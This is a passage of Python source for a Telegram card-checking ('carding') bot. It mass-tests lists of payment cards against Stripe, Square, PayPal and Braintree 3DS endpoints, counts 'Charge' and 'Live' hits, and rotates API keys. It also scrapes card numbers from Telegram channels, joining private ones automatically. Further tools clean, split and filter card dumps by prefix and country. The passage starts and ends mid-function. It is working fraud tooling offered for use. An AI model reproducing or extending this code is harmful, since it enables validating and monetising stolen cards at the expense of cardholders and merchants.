        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            lines = f.readlines()
        valid_cards = []
        for line in lines:
            valid_cards.extend(extract_cards_from_text(line))
        total = len(valid_cards)
        us = get_user_status(user_id)
        for card_full in valid_cards:
            if stop_users.get(user_id):
                await bot.send_message(chat_id, premium_emoji("🛑 Stopped."))
                return
            counter += 1
            t0 = time.time()
            klist = list(STRIPE_KEYS.keys())
            if not klist:
                await bot.send_message(chat_id, premium_emoji("❌ No Stripe keys."))
                return
            kid = klist[(counter - 1) % len(klist)]
            result = await loop.run_in_executor(None, check_stripe_sync, card_full, kid)
            taken = round(time.time() - t0, 2)
            ru = str(result).upper()
            if "CHARGE" in ru:
                approved += 1
                text = await format_stripe_response(card_full, result, taken, username, us, "Mass")
                msg = await bot.send_message(chat_id, text)
                try: await bot.pin_chat_message(chat_id, msg.message_id, disable_notification=True)
                except Exception: pass
                hit_counter += 1
                await send_hit(chat_id, hit_counter, username, "🔥 Charge", result, gateway_name)
            elif "INSUFFICIENT" in ru or "LIVE" in ru:
                live += 1
                text = await format_stripe_response(card_full, result, taken, username, us, "Mass")
                await bot.send_message(chat_id, text)
                hit_counter += 1
                await send_hit(chat_id, hit_counter, username, "💵 Insufficient Funds", result, gateway_name)
            else: declined += 1
            markup = kb([[{"text": "🛑 STOP", "callback_data": f"stop_mass_{user_id}"}]])
            panel = f"""⚡ {gateway_name}
🔑 𝐊𝐞𝐲 #{kid}
⏱ 𝐓𝐢𝐦𝐞: <code>{taken}s</code>
⚡ 𝐑𝐞𝐬𝐮𝐥𝐭: <code>{result[:80]}</code>
- - - - - - - - - - - - - - - -
🔥 𝐂𝐡𝐚𝐫𝐠𝐞: <code>{approved}</code>
💵 𝐋𝐢𝐯𝐞: <code>{live}</code>
❌ 𝐃𝐞𝐜𝐥𝐢𝐧𝐞𝐝: <code>{declined}</code>
- - - - - - - - - - - - - - - -
💳 𝐂𝐚𝐫𝐝: <code>{card_full}</code>
- - - - - - - - - - - - - - - -
📊 𝐓𝐨𝐭𝐚𝐥: <code>{counter}/{total}</code>"""
            try:
                await bot.edit_message_text(premium_emoji(panel), chat_id, panel_msg.message_id, reply_markup=markup)
            except Exception: pass
            await asyncio.sleep(1)
        await bot.send_message(chat_id, premium_emoji("🚀 Stripe complete."))
    except Exception as e:
        await bot.send_message(chat_id, premium_emoji(f"❌ Error: {e}"))

async def process_square_file(file_path, chat_id, gateway_name="Square 1$", username="Unknown"):
    global hit_counter
    if not HAS_PLAYWRIGHT:
        await bot.send_message(chat_id, premium_emoji("❌ Playwright not installed on the server."))
        return
    user_id = chat_id
    stop_users[user_id] = False
    try:
        charge = live = declined = errors = 0
        counter = 0
        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            lines = f.readlines()
        valid_cards = []
        for line in lines:
            valid_cards.extend(extract_cards_from_text(line))
        total = len(valid_cards)
        if total == 0:
            await bot.send_message(chat_id, premium_emoji("❌ No valid cards found."))
            return
        panel_msg = await bot.send_message(chat_id, premium_emoji("🧪 Square 1$ Checking..."))
        us = get_user_status(user_id)
        for card_full in valid_cards:
            if stop_users.get(user_id):
                await bot.send_message(chat_id, premium_emoji("🛑 Stopped."))
                return
            counter += 1
            t0 = time.time()
            result = await check_square_card(card_full)
            taken = round(time.time() - t0, 2)
            status = result.get("status", "ERROR")
            msg = result.get("message", "")
            if status == "CHARGE":
                charge += 1
                text = await format_square_response(card_full, result, taken, username, us, "Mass")
                m = await bot.send_message(chat_id, text)
                try: await bot.pin_chat_message(chat_id, m.message_id, disable_notification=True)
                except Exception: pass
                hit_counter += 1
                await send_hit(chat_id, hit_counter, username, "🔥 Charge $1", msg, gateway_name)
            elif status == "LIVE":
                live += 1
                text = await format_square_response(card_full, result, taken, username, us, "Mass")
                await bot.send_message(chat_id, text)
                hit_counter += 1
                await send_hit(chat_id, hit_counter, username, "💵 Live (Insufficient)", msg, gateway_name)
            elif status == "DECLINED":
                declined += 1
            else:
                errors += 1
            markup = kb([[{"text": "🛑 STOP", "callback_data": f"stop_mass_{user_id}"}]])
            panel = f"""⚡ {gateway_name}
⏱ 𝐓𝐢𝐦𝐞: <code>{taken}s</code>
⚡ 𝐑𝐞𝐬𝐮𝐥𝐭: <code>{msg[:80]}</code>
- - - - - - - - - - - - - - - -
🔥 𝐂𝐡𝐚𝐫𝐠𝐞: <code>{charge}</code>
💵 𝐋𝐢𝐯𝐞: <code>{live}</code>
❌ 𝐃𝐞𝐜𝐥𝐢𝐧𝐞𝐝: <code>{declined}</code>
⚠️ 𝐄𝐫𝐫𝐨𝐫: <code>{errors}</code>
- - - - - - - - - - - - - - - -
💳 𝐂𝐚𝐫𝐝: <code>{card_full}</code>
- - - - - - - - - - - - - - - -
📊 𝐓𝐨𝐭𝐚𝐥: <code>{counter}/{total}</code>"""
            try:
                await bot.edit_message_text(premium_emoji(panel), chat_id, panel_msg.message_id, reply_markup=markup)
            except Exception: pass
            await asyncio.sleep(1)
        await bot.send_message(chat_id, premium_emoji(f"🚀 {gateway_name} complete!\n📊 Total: {counter} | 🔥 {charge} | 💵 {live} | ❌ {declined} | ⚠️ {errors}"))
    except Exception as e:
        await bot.send_message(chat_id, premium_emoji(f"❌ Error: {e}"))

# ==================== /scr ====================
async def _resolve_channel(link):
    link = link.strip()
    if "t.me/+" in link or "joinchat" in link:
        m = re.search(r'(?:t\.me/\+|joinchat/)([A-Za-z0-9_-]+)', link)
        if not m: return None, "Invalid invite link", None, False, False
        ih = m.group(1)
        try:
            info = await tg_client(CheckChatInviteRequest(ih))
            if isinstance(info, tl_types.ChatInviteAlready): return info.chat, None, ih, False, False
            if isinstance(info, tl_types.ChatInvitePeek): return info.chat, None, ih, False, False
            if isinstance(info, tl_types.ChatInvite): return None, None, ih, True, False
        except FloodWaitError as e: return None, f"FloodWait: {e.seconds}s", ih, False, False
        except Exception as e: return None, f"Invite check failed: {e}", ih, False, False
        return None, None, ih, True, False
    m = re.match(r'https?://t\.me/([A-Za-z0-9_]{4,})', link) or re.match(r'@?([A-Za-z0-9_]{4,})', link)
    if not m: return None, "Invalid link", None, False, False
    un = m.group(1)
    try:
        e = await tg_client.get_entity(un)
        return e, None, None, False, False
    except ChannelPrivateError: return None, "private", None, False, False
    except UsernameNotOccupiedError: return None, "not_found", None, False, False
    except UsernameInvalidError: return None, "invalid_username", None, False, False
    except Exception as e:
        s = str(e).lower()
        if "stars" in s or "premium" in s: return None, "stars_required", None, False, True
        return None, f"resolve_error: {e}", None, False, False

async def _join_channel(link, ih):
    if ih:
        try:
            await tg_client(ImportChatInviteRequest(ih))
            return True, None, False
        except InviteRequestSentError: return False, "join_request_sent", False
        except FloodWaitError as e: return False, f"floodwait_{e.seconds}", False
        except Exception as e:
            s = str(e).lower()
            if "stars" in s or "payment" in s: return False, "stars_required", True
            return False, f"join_failed: {e}", False
    try:
        e = await tg_client.get_entity(link)
        await tg_client(JoinChannelRequest(e))
        return True, None, False
    except InviteRequestSentError: return False, "join_request_sent", False
    except Exception as e:
        s = str(e).lower()
        if "stars" in s or "payment" in s: return False, "stars_required", True
        return False, f"join_failed: {e}", False

async def scrape_channel(link, amount, user_id):
    if not tg_client:
        return {"error": "Telethon not configured. Use /set_session first."}
    limit = get_scr_limit(user_id)
    if amount > limit:
        return {"error": f"Limit exceeded. Your max is {limit} per call."}
    t_start = time.time()
    entity, err, ih, needs_join, is_stars = await _resolve_channel(link)
    if err == "private": return {"error": "Channel is private and you're not a member."}
    if err == "not_found": return {"error": "Channel/Group not found."}
    if err == "invalid_username": return {"error": "Invalid username."}
    if err == "stars_required" or is_stars: return {"error": "stars_required", "stars": True, "link": link}
    if err and not needs_join: return {"error": err}
    if needs_join:
        joined, jerr, sflag = await _join_channel(link, ih)
        if sflag: return {"error": "stars_required", "stars": True, "link": link}
        if jerr == "join_request_sent": return {"error": "join_request_sent"}
        if jerr and jerr.startswith("floodwait"): return {"error": jerr}
        if not joined and jerr: return {"error": jerr}
        entity, err, _, _, _ = await _resolve_channel(link)
        if not entity: return {"error": f"Joined but cannot resolve: {err}"}
    if not entity: return {"error": "Cannot resolve entity."}
    cards = set()
    removed = 0
    scanned = 0
    async for msg in tg_client.iter_messages(entity, limit=None):
        scanned += 1
        if not msg or not msg.message: continue
        for c in extract_cards_from_text(msg.message):
            if len(cards) >= amount: break
            if is_expired(c): removed += 1; continue
            cards.add(c)
        if len(cards) >= amount: break
        if scanned > amount * 50 + 5000: break
    return {"cards": list(cards), "found": len(cards), "removed": removed,
            "scanned": scanned, "time": round(time.time() - t_start, 2), "amount": amount}

# ==================== Tools ====================
async def _download_doc(message):
    os.makedirs("downloads", exist_ok=True)
    fi = await bot.get_file(message.document.file_id)
    df = await bot.download_file(fi.file_path)
    fp = f"downloads/{message.document.file_id}.txt"
    with open(fp, 'wb') as f:
        f.write(df)
    return fp

@bot.message_handler(commands=['clean'])
async def clean_command(message):
    if banned_guard(message): return
    if not message.reply_to_message or not message.reply_to_message.document:
        await bot.reply_to(message, premium_emoji("💡 Reply to a file with /clean")); return
    msg = await bot.reply_to(message, premium_emoji("🧹 Cleaning..."))
    try:
        fp = await _download_doc(message.reply_to_message)
        with open(fp, 'r', encoding='utf-8', errors='ignore') as f:
            lines = f.readlines()
        total = len(lines)
        valid = []
        seen = set()
        removed = 0
        for line in lines:
            found = extract_cards_from_text(line)
            if not found: removed += 1; continue
            for c in found:
                if is_expired(c): removed += 1; continue
                if c in seen: removed += 1; continue
                seen.add(c); valid.append(c)
        out = f"downloads/clean_{message.from_user.id}_{int(time.time())}.txt"
        with open(out, 'w', encoding='utf-8') as f:
            for c in valid: f.write(c + "\n")
        pct = (len(valid) / total * 100) if total else 0
        text = f"""🧹 𝐂𝐥𝐞𝐚𝐧 𝐂𝐨𝐦𝐩𝐥𝐞𝐭𝐞!
- - - - - - - - - - - - - - - -
📊 𝐓𝐨𝐭𝐚𝐥: <code>{total}</code>
✅ 𝐊𝐞𝐩𝐭: <code>{len(valid)}</code>
❌ 𝐑𝐞𝐦𝐨𝐯𝐞𝐝: <code>{removed}</code>
📈 𝐏𝐫𝐢𝐯𝐚𝐭𝐞 %: <code>{pct:.1f}%</code>
- - - - - - - - - - - - - - - -
🤖 checker v1"""
        await bot.edit_message_text(premium_emoji(text), message.chat.id, msg.message_id)
        if valid:
            with open(out, 'rb') as f:
                await bot.send_document(message.chat.id, f, caption=premium_emoji(f"✅ Cleaned ({len(valid)})"))
        try: os.remove(fp); os.remove(out)
        except Exception: pass
    except Exception as e:
        await bot.edit_message_text(premium_emoji(f"❌ Error: {e}"), message.chat.id, msg.message_id)

@bot.message_handler(commands=['split'])
async def split_command(message):
    if banned_guard(message): return
    if not message.reply_to_message or not message.reply_to_message.document:
        await bot.reply_to(message, premium_emoji("💡 Reply to a file with /split [number]")); return
    args = message.text.split()[1:]
    if not args:
        await bot.reply_to(message, premium_emoji("💡 Usage: <code>/split [parts]</code>")); return
    try:
        np = int(args[0])
        if np < 2:
            await bot.reply_to(message, premium_emoji("❌ Minimum parts is 2")); return
    except Exception:
        await bot.reply_to(message, premium_emoji("❌ Invalid number")); return
    msg = await bot.reply_to(message, premium_emoji("📁 Splitting..."))
    try:
        fp = await _download_doc(message.reply_to_message)
        with open(fp, 'r', encoding='utf-8', errors='ignore') as f:
            lines = f.readlines()
        cards = []
        for line in lines:
            cards.extend(extract_cards_from_text(line))
        total = len(cards)
        if total == 0:
            await bot.edit_message_text(premium_emoji("❌ No valid cards."), message.chat.id, msg.message_id)
            try: os.remove(fp)
            except Exception: pass
            return
        per = total // np
        if per < SPLIT_MIN_PER_PART:
            mx = max(2, total // SPLIT_MIN_PER_PART)
            await bot.edit_message_text(premium_emoji(f"❌ Cannot split into {np} parts.\n\n📊 Total: <code>{total}</code>\n📉 Min/part: <code>{SPLIT_MIN_PER_PART}</code>\n✅ Max parts: <code>{mx}</code>"), message.chat.id, msg.message_id)
            try: os.remove(fp)
            except Exception: pass
            return
        username = message.from_user.username or message.from_user.first_name or "Unknown"
        text = f"""📁 𝐏𝐚𝐫𝐭𝐬 𝐂𝐨𝐦𝐩𝐥𝐞𝐭𝐞!
- - - - - - - - - - - - - - - -
⚡ 𝐏𝐚𝐫𝐭𝐬: <code>{np}</code>
⚡ 𝐏𝐞𝐫 𝐏𝐚𝐫𝐭: <code>{per}</code>
⚡ 𝐓𝐨𝐭𝐚𝐥: <code>{total}</code>
- - - - - - - - - - - - - - - -
⚡ 𝐁𝐲: @{username}
- - - - - - - - - - - - - - - -
🤖 checker v1"""
        await bot.edit_message_text(premium_emoji(text), message.chat.id, msg.message_id)
        for i in range(np):
            s = i * per
            e = s + per if i < np - 1 else total
            part = cards[s:e]
            pf = f"downloads/part_{i+1}_{message.from_user.id}_{int(time.time())}.txt"
            with open(pf, 'w', encoding='utf-8') as f:
                for c in part: f.write(c + "\n")
            with open(pf, 'rb') as f:
                await bot.send_document(message.chat.id, f, caption=premium_emoji(f"📁 Part {i+1}/{np} - {len(part)} cards"))
            os.remove(pf)
        os.remove(fp)
    except Exception as e:
        await bot.edit_message_text(premium_emoji(f"❌ Error: {e}"), message.chat.id, msg.message_id)

@bot.message_handler(commands=['bin'])
async def bin_search(message):
    if banned_guard(message): return
    args = message.text.split()[1:]
    if not args:
        await bot.reply_to(message, premium_emoji("💡 Usage: <code>/bin 531260</code>")); return
    prefix = args[0].strip()
    if len(prefix) < 6 or not prefix.isdigit():
        await bot.reply_to(message, premium_emoji("❌ Prefix must be at least 6 digits")); return
    msg = await bot.reply_to(message, premium_emoji(f"🔍 Searching <code>{prefix}</code>..."))
    try:
        found = []
        for sd in ["downloads", "."]:
            if not os.path.exists(sd): continue
            for fn in os.listdir(sd):
                if not fn.endswith('.txt'): continue
                try:
                    with open(os.path.join(sd, fn), 'r', encoding='utf-8', errors='ignore') as f:
                        for line in f:
                            for c in extract_cards_from_text(line):
                                if c.startswith(prefix): found.append(c)
                except Exception: continue
        found = list(set(found))
        if not found:
            await bot.edit_message_text(premium_emoji(f"❌ No cards starting with <code>{prefix}</code>"), message.chat.id, msg.message_id)
            return
        rf = f"downloads/bin_{prefix}_{message.from_user.id}_{int(time.time())}.txt"
        with open(rf, 'w', encoding='utf-8') as f:
            for c in found: f.write(c + "\n")
        text = f"""🔍 𝐁𝐈𝐍 𝐒𝐞𝐚𝐫𝐜𝐡
- - - - - - - - - - - - - - - -
🔢 𝐏𝐫𝐞𝐟𝐢𝐱: <code>{prefix}</code>
📊 𝐅𝐨𝐮𝐧𝐝: <code>{len(found)}</code>
- - - - - - - - - - - - - - - -
🤖 checker v1"""
        await bot.edit_message_text(premium_emoji(text), message.chat.id, msg.message_id)
        with open(rf, 'rb') as f:
            await bot.send_document(message.chat.id, f, caption=premium_emoji(f"📁 {len(found)} cards"))
        os.remove(rf)
    except Exception as e:
        await bot.edit_message_text(premium_emoji(f"❌ Error: {e}"), message.chat.id, msg.message_id)

# ==================== /fl ====================
FL_STORAGE = {}

def _cards_from_file(fp):
    if not os.path.exists(fp): return []
    seen = set()
    with open(fp, 'r', encoding='utf-8', errors='ignore') as f:
        for line in f:
            for c in extract_cards_from_text(line):
                if c in seen: continue
                seen.add(c)
    return list(seen)

async def _resolve_countries(cards):
    out = {}
    bin_cache = {}
    for c in cards:
        b = c[:6]
        if b not in bin_cache:
            try: bin_cache[b] = await get_country_code(b)
            except Exception: bin_cache[b] = "Unknown"
        country = bin_cache[b] or "Unknown"
        out.setdefault(country, []).append(c)
    return out

@bot.message_handler(commands=['fl'])
async def fl_command(message):
    if banned_guard(message): return
    args = message.text.split()[1:]
    if args:
        target = args[0].strip().upper()
        if not message.reply_to_message or not message.reply_to_message.document:
            await bot.reply_to(message, premium_emoji("💡 Reply to a file with <code>/fl US</code>")); return
        msg = await bot.reply_to(message, premium_emoji(f"🌐 Filtering for <code>{target}</code>..."))
        try:
            fp = await _download_doc(message.reply_to_message)
            cards = _cards_from_file(fp)
            out = await _resolve_countries(cards)
            tc = []
            for cn, cs in out.items():
                if cn.upper() == target or target in cn.upper(): tc.extend(cs)
            if not tc:
                await bot.edit_message_text(premium_emoji(f"❌ No cards for <code>{target}</code>"), message.chat.id, msg.message_id)
                try: os.remove(fp)
                except Exception: pass
                return
            rf = f"downloads/fl_{target}_{message.from_user.id}_{int(time.time())}.txt"
            with open(rf, 'w', encoding='utf-8') as f:
                for c in tc: f.write(c + "\n")
            await bot.edit_message_text(premium_emoji(f"✅ Found <code>{len(tc)}</code> cards for <code>{target}</code>"), message.chat.id, msg.message_id)
            with open(rf, 'rb') as f:
                await bot.send_document(message.chat.id, f, caption=premium_emoji(f"🌐 {target} — {len(tc)} cards"))
            try: os.remove(fp); os.remove(rf)
            except Exception: pass
        except Exception as e:
            await bot.edit_message_text(premium_emoji(f"❌ Error: {e}"), message.chat.id, msg.message_id)
        return
    if not message.reply_to_message or not message.reply_to_message.document:
        await bot.reply_to(message, premium_emoji("💡 Reply to a file with <code>/fl</code> or <code>/fl US</code>")); return
    msg = await bot.reply_to(message, premium_emoji("🌐 Analyzing countries..."))
    try:
        fp = await _download_doc(message.reply_to_message)
        cards = _cards_from_file(fp)
        if not cards:
            await bot.edit_message_text(premium_emoji("❌ No valid cards."), message.chat.id, msg.message_id)
            try: os.remove(fp)
            except Exception: pass
            return
        out = await _resolve_countries(cards)
        sk = f"{message.from_user.id}_{int(time.time())}"
        FL_STORAGE[sk] = {"fp": fp, "country_map": out, "chat_id": message.chat.id}
        sc = sorted(out.items(), key=lambda kv: len(kv[1]), reverse=True)
        lines = ["🌐 <b>Countries found:</b>", ""]
        rows = []
        for cn, cs in sc: lines.append(f"• <b>{cn}</b> — <code>{len(cs)}</code>")
        lines.append("")
        lines.append("👇 Tap a country to filter:")
        buttons = []
        for cn, cs in sc[:40]:
            if not cn or cn.lower() == "unknown": continue
            buttons.append({"text": f"{cn} ({len(cs)})", "callback_data": f"fl_pick_{sk}_{cn}"[:64]})
        for i in range(0, len(buttons), 2): rows.append(buttons[i:i+2])
        await bot.edit_message_text(premium_emoji("\n".join(lines)), message.chat.id, msg.message_id, reply_markup=kb(rows))
    except Exception as e:
        await bot.edit_message_text(premium_emoji(f"❌ Error: {e}"), message.chat.id, msg.message_id)

@bot.callback_query_handler(func=lambda call: call.data.startswith("fl_pick_"))
async def fl_pick_callback(call):
    try: await bot.answer_callback_query(call.id)
    except Exception: pass
    try:
        parts = call.data.split("_", 3)
        sk = parts[2]
        cn = parts[3] if len(parts) > 3 else ""
        entry = FL_STORAGE.get(sk)
        if not entry:
            try: await bot.answer_callback_query(call.id, "Expired. Run /fl again.", show_alert=True)
            except Exception: pass
            return
        ccards = None
        for c, cs in entry["country_map"].items():
            if c.upper() == cn.upper(): ccards = cs; break
        if not ccards:
            try: await bot.answer_callback_query(call.id, "No cards for this country.", show_alert=True)
            except Exception: pass
            return
        rf = f"downloads/fl_{cn}_{int(time.time())}.txt"
        with open(rf, 'w', encoding='utf-8') as f:
            for c in ccards: f.write(c + "\n")
        with open(rf, 'rb') as f:
            await bot.send_document(entry["chat_id"], f, caption=premium_emoji(f"🌐 <b>{cn}</b> — <code>{len(ccards)}</code> cards"))
        try: os.remove(rf)
        except Exception: pass
    except Exception as e:
        try: await bot.answer_callback_query(call.id, f"Error: {e}", show_alert=True)
        except Exception: pass

# ==================== /scr ====================
@bot.message_handler(commands=['scr'])
async def scr_command(message):
    if banned_guard(message): return
    args = message.text.split()[1:]
    if len(args) < 2:
        await bot.reply_to(message, premium_emoji("💡 Usage: <code>/scr [link] [amount]</code>")); return
    link = args[0].strip()
    try:
        amount = int(args[1])
        if amount <= 0: raise ValueError
    except Exception:
        await bot.reply_to(message, premium_emoji("❌ Invalid amount.")); return
    user_id = message.from_user.id
    limit = get_scr_limit(user_id)
    if amount > limit:
        await bot.reply_to(message, premium_emoji(f"❌ Max {limit} for your tier.")); return
    if not tg_client:
        await bot.reply_to(message, premium_emoji("❌ Telethon not configured. Ask admin to use /set_session.")); return
    msg = await bot.reply_to(message, premium_emoji(f"📥 Scraping <code>{link}</code> for {amount} cards..."))
    try:
        res = await scrape_channel(link, amount, user_id)
        if res.get("error") == "stars_required":
            await bot.edit_message_text(premium_emoji(f"⭐ <b>Channel requires Telegram Stars.</b>\n\n🔗 {link}\n\nPay for the channel, then re-run /scr."), message.chat.id, msg.message_id)
            return
        if res.get("error") == "join_request_sent":
            await bot.edit_message_text(premium_emoji(f"⏳ <b>Join request sent.</b>\n\nWait for admin approval on <code>{link}</code>."), message.chat.id, msg.message_id)
            return
        if res.get("error"):
            await bot.edit_message_text(premium_emoji(f"❌ {res['error']}"), message.chat.id, msg.message_id); return
        cards = res["cards"]; found = res["found"]; removed = res["removed"]
        taken = res["time"]; amt = res["amount"]
        un = message.from_user.username or message.from_user.first_name or "Unknown"
        if found == 0:
            await bot.edit_message_text(premium_emoji("❌ No cards extracted."), message.chat.id, msg.message_id); return
        rf = f"downloads/scr_{user_id}_{int(time.time())}.txt"
        with open(rf, 'w', encoding='utf-8') as f:
            for c in cards: f.write(c + "\n")
        cond = f"\n• 𝐂𝐨𝐧𝐝𝐢𝐭𝐢𝐨𝐧: channel only had <code>{found}</code>" if found < amt else ""
        text = f"""📥 𝐒𝐜𝐫𝐚𝐩𝐞 𝐑𝐞𝐬𝐮𝐥𝐭
- - - - - - - - - - - - - - - -
🔗 𝐋𝐢𝐧𝐤: <code>{link}</code>
🎯 𝐀𝐦𝐨𝐮𝐧𝐭: <code>{amt}</code>
✅ 𝐅𝐨𝐮𝐧𝐝: <code>{found}</code>
🗑 𝐑𝐞𝐦𝐨𝐯𝐞𝐝: <code>{removed}</code>{cond}
⏱ 𝐓𝐢𝐦𝐞: <code>{taken}s</code>
👤 𝐑𝐞𝐪 𝐁𝐲: @{un}
- - - - - - - - - - - - - - - -
🤖 checker v1"""
        await bot.edit_message_text(premium_emoji(text), message.chat.id, msg.message_id)
        with open(rf, 'rb') as f:
            await bot.send_document(message.chat.id, f, caption=premium_emoji(f"📥 {found} cards extracted"))
        try: os.remove(rf)
        except Exception: pass
    except Exception as e:
        await bot.edit_message_text(premium_emoji(f"❌ Error: {e}"), message.chat.id, msg.message_id)

# ==================== Menus & Panels ====================
def _main_menu_rows():
    return [
        [{"text": "Gateways Auth", "callback_data": "auth_panel", "style": "success", "icon_custom_emoji_id": PREMIUM_EMOJI_IDS["BOT"]},
         {"text": "Gateways Charge", "callback_data": "check_panel", "style": "primary", "icon_custom_emoji_id": PREMIUM_EMOJI_IDS["GATE"]}],
        [{"text": "Plans", "callback_data": "vip_cmds", "style": "primary", "icon_custom_emoji_id": PREMIUM_EMOJI_IDS["VIP"]},
         {"text": "Tools", "callback_data": "tools_panel", "style": "primary", "icon_custom_emoji_id": PREMIUM_EMOJI_IDS["TOOLS"]}],
        [{"text": "My Account", "callback_data": "my_account", "style": "danger", "icon_custom_emoji_id": PREMIUM_EMOJI_IDS["ADMIN"]}],
    ]

@bot.message_handler(commands=['start'])
async def start(message):
    if banned_guard(message): return
    ALL_USERS.add(message.from_user.id)
    un = message.from_user.username or "No Username"
    text = premium_emoji(f"⚡ Welcome! @{un} ⚡\n- - - - - - - - - - - - - - - - - - - - - -\n🚀 Bot Status: Online")
    await bot.send_message(message.chat.id, text, reply_markup=kb(_main_menu_rows()))

@bot.callback_query_handler(func=lambda call: call.data == "auth_panel")
async def auth_panel_cb(call):
    try: await bot.answer_callback_query(call.id)
    except Exception: pass
    text = premium_emoji(
        "🔐 <b>AUTH GATEWAYS</b>\n\n"
        "💳 <b>Braintree 3DS</b>\n"
        "<code>/vbv [card]</code>\n\n"
        "<b>Example:</b>\n"
        "<code>/vbv 4111111111111111|12|25|123</code>\n"
        "<code>/vbv 4111111111111111|12|2025|123</code>\n\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "Statuses:\n"
        "✅ PASSED — 3DS authenticated\n"
        "🔐 OTP_REQUIRED — challenge needed\n"
        "⚠️ NOT_ENROLLED — not in 3DS\n"
        "🚫 DECLINED — rejected\n"
        "❌ FAILED — tokenize failed"
    )
    back = [[{"text": "Back", "callback_data": "back_start", "style": "danger"}]]
    try: await bot.edit_message_text(text, call.message.chat.id, call.message.message_id, reply_markup=kb(back))
    except Exception: pass

@bot.callback_query_handler(func=lambda call: call.data == "tools_panel")
async def tools_panel_cb(call):
    try: await bot.answer_callback_query(call.id)
    except Exception: pass
    text = premium_emoji(
        "🔧 <b>TOOLS PANEL</b>\n\n"
        "🧹 <code>/clean</code> — reply to file: filter expired + duplicates\n"
        "📁 <code>/split [parts]</code> — reply to file: split (min 300/part)\n"
        "🔍 <code>/bin [prefix]</code> — search cards by 6+ digit prefix\n"
        "🌐 <code>/fl</code> — reply to file: show countries, tap to filter\n"
        "🌐 <code>/fl US</code> — reply to file: filter directly\n"
        "📥 <code>/scr [link] [amount]</code> — scrape from Telegram channel\n\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "📌 <b>Examples:</b>\n"
        "<code>/split 10</code>\n"
        "<code>/bin 531260</code>\n"
        "<code>/fl US</code>\n"
        "<code>/scr https://t.me/+xxxx 5000</code>"
    )
    back = [[{"text": "Back", "callback_data": "back_start", "style": "danger"}]]
    try: await bot.edit_message_text(text, call.message.chat.id, call.message.message_id, reply_markup=kb(back))
    except Exception: pass

@bot.callback_query_handler(func=lambda call: call.data == "my_account")
async def my_account_cb(call):
    try: await bot.answer_callback_query(call.id)
    except Exception: pass
    un = call.from_user.username or "No Username"
    us = get_user_status(call.from_user.id)
    text = premium_emoji(f"👤 MY ACCOUNT:\n🆔 ID: <code>{call.from_user.id}</code>\n👤 Username: @{un}\n💎 Status: {us}")
    back = [[{"text": "Back", "callback_data": "back_start", "style": "danger"}]]
    try: await bot.edit_message_text(text, call.message.chat.id, call.message.message_id, reply_markup=kb(back))
    except Exception: pass

@bot.callback_query_handler(func=lambda call: call.data == "back_start")
async def back_start_cb(call):
    try: await bot.answer_callback_query(call.id)
    except Exception: pass
    un = call.from_user.username or "No Username"
    text = premium_emoji(f"⚡ Welcome! @{un} ⚡\n- - - - - - - - - - - - - - - -\n🚀 Bot Status: Online")
    try: await bot.edit_message_text(text, call.message.chat.id, call.message.message_id, reply_markup=kb(_main_menu_rows()))
    except Exception: pass

@bot.callback_query_handler(func=lambda call: call.data == "vip_cmds")
async def vip_cmds_cb(call):
    try: await bot.answer_callback_query(call.id)
    except Exception: pass
    text = premium_emoji(
        "💎 PLANS:\n\n"
        "🚧 Pricing not opened yet\n\n"
        "🤖 <b>FREE COMMANDS:</b>\n"
        "• /start\n• /pp [card]\n• /st [card]\n• /vbv [card]\n"
        "• /sq [card]\n• /clean\n• /split [parts]\n• /bin [prefix]\n• /fl\n"
        "• /scr [link] [amount] — up to 10k\n• /stop\n• /code [key]"
    )
    back = [[{"text": "Back", "callback_data": "back_start", "style": "danger"}]]
    try: await bot.edit_message_text(text, call.message.chat.id, call.message.message_id, reply_markup=kb(back))
    except Exception: pass

@bot.callback_query_handler(func=lambda call: call.data == "check_panel")
async def check_panel_cb(call):
    try: await bot.answer_callback_query(call.id)
    except Exception: pass
    text = premium_emoji("💳 Choose check type:")
    rows = [
        [{"text": "PayPal", "callback_data": "check_paypal", "style": "primary", "icon_custom_emoji_id": PREMIUM_EMOJI_IDS["PAYPAL"]}],
        [{"text": "Stripe", "callback_data": "check_stripe", "style": "primary", "icon_custom_emoji_id": PREMIUM_EMOJI_IDS["STRIPE"]}],
        [{"text": "Square 1$", "callback_data": "check_square", "style": "success", "icon_custom_emoji_id": PREMIUM_EMOJI_IDS["BOT"]}],
        [{"text": "Back", "callback_data": "back_start", "style": "danger"}],
    ]
    try: await bot.edit_message_text(text, call.message.chat.id, call.message.message_id, reply_markup=kb(rows))
    except Exception: pass

@bot.callback_query_handler(func=lambda call: call.data == "check_paypal")
async def check_paypal_cb(call):
    try: await bot.answer_callback_query(call.id)
    except Exception: pass
    try: await bot.edit_message_text(premium_emoji("💳 Send card:\n<code>/pp [card]</code>"), call.message.chat.id, call.message.message_id)
    except Exception: pass

@bot.callback_query_handler(func=lambda call: call.data == "check_stripe")
async def check_stripe_cb(call):
    try: await bot.answer_callback_query(call.id)
    except Exception: pass
    try: await bot.edit_message_text(premium_emoji("💳 Send card:\n<code>/st [card]</code>"), call.message.chat.id, call.message.message_id)
    except Exception: pass

@bot.callback_query_handler(func=lambda call: call.data == "check_square")
async def check_square_cb(call):
    try: await bot.answer_callback_query(call.id)
    except Exception: pass
    try: await bot.edit_message_text(premium_emoji("🧪 Send card:\n<code>/sq [card]</code>\n\nExample:\n<code>/sq 5405344138117744|05|2027|775</code>"), call.message.chat.id, call.message.message_id)
    except Exception: pass

@bot.callback_query_handler(func=lambda call: call.data.startswith("stop_mass_"))
async def stop_mass_callback(call):
    try: await bot.answer_callback_query(call.id, "🛑 Stopping...")
    except Exception: pass
    try:
        uid = int(call.data.split("_")[2])
        stop_users[uid] = True
    except Exception: pass

# ==================== Single Checks ====================
@bot.message_handler(commands=['pp'])
async def pp(message):
    if banned_guard(message): return
    global hit_counter, gateway_index
    uid = message.from_user.id
    ALL_USERS.add(uid)
    if uid not in ADMINS and (uid not in VIP_USERS or VIP_USERS[uid] < time.time()):
        now = time.time()
        if now - last_check_time.get(uid, 0) < ANTI_SPAM_SECONDS:
            await bot.reply_to(message, premium_emoji(f"⏳ Wait {ANTI_SPAM_SECONDS}s.")); return
        last_check_time[uid] = now
    args = message.text.split()[1:]
    if not args:
        await bot.reply_to(message, premium_emoji("💡 Usage: <code>/pp [card]</code>")); return
    card = " ".join(args)
    gnum, gurl, gname = 0, None, "PayPal"
    if GATEWAYS:
        gnum = (gateway_index % len(GATEWAYS)) + 1
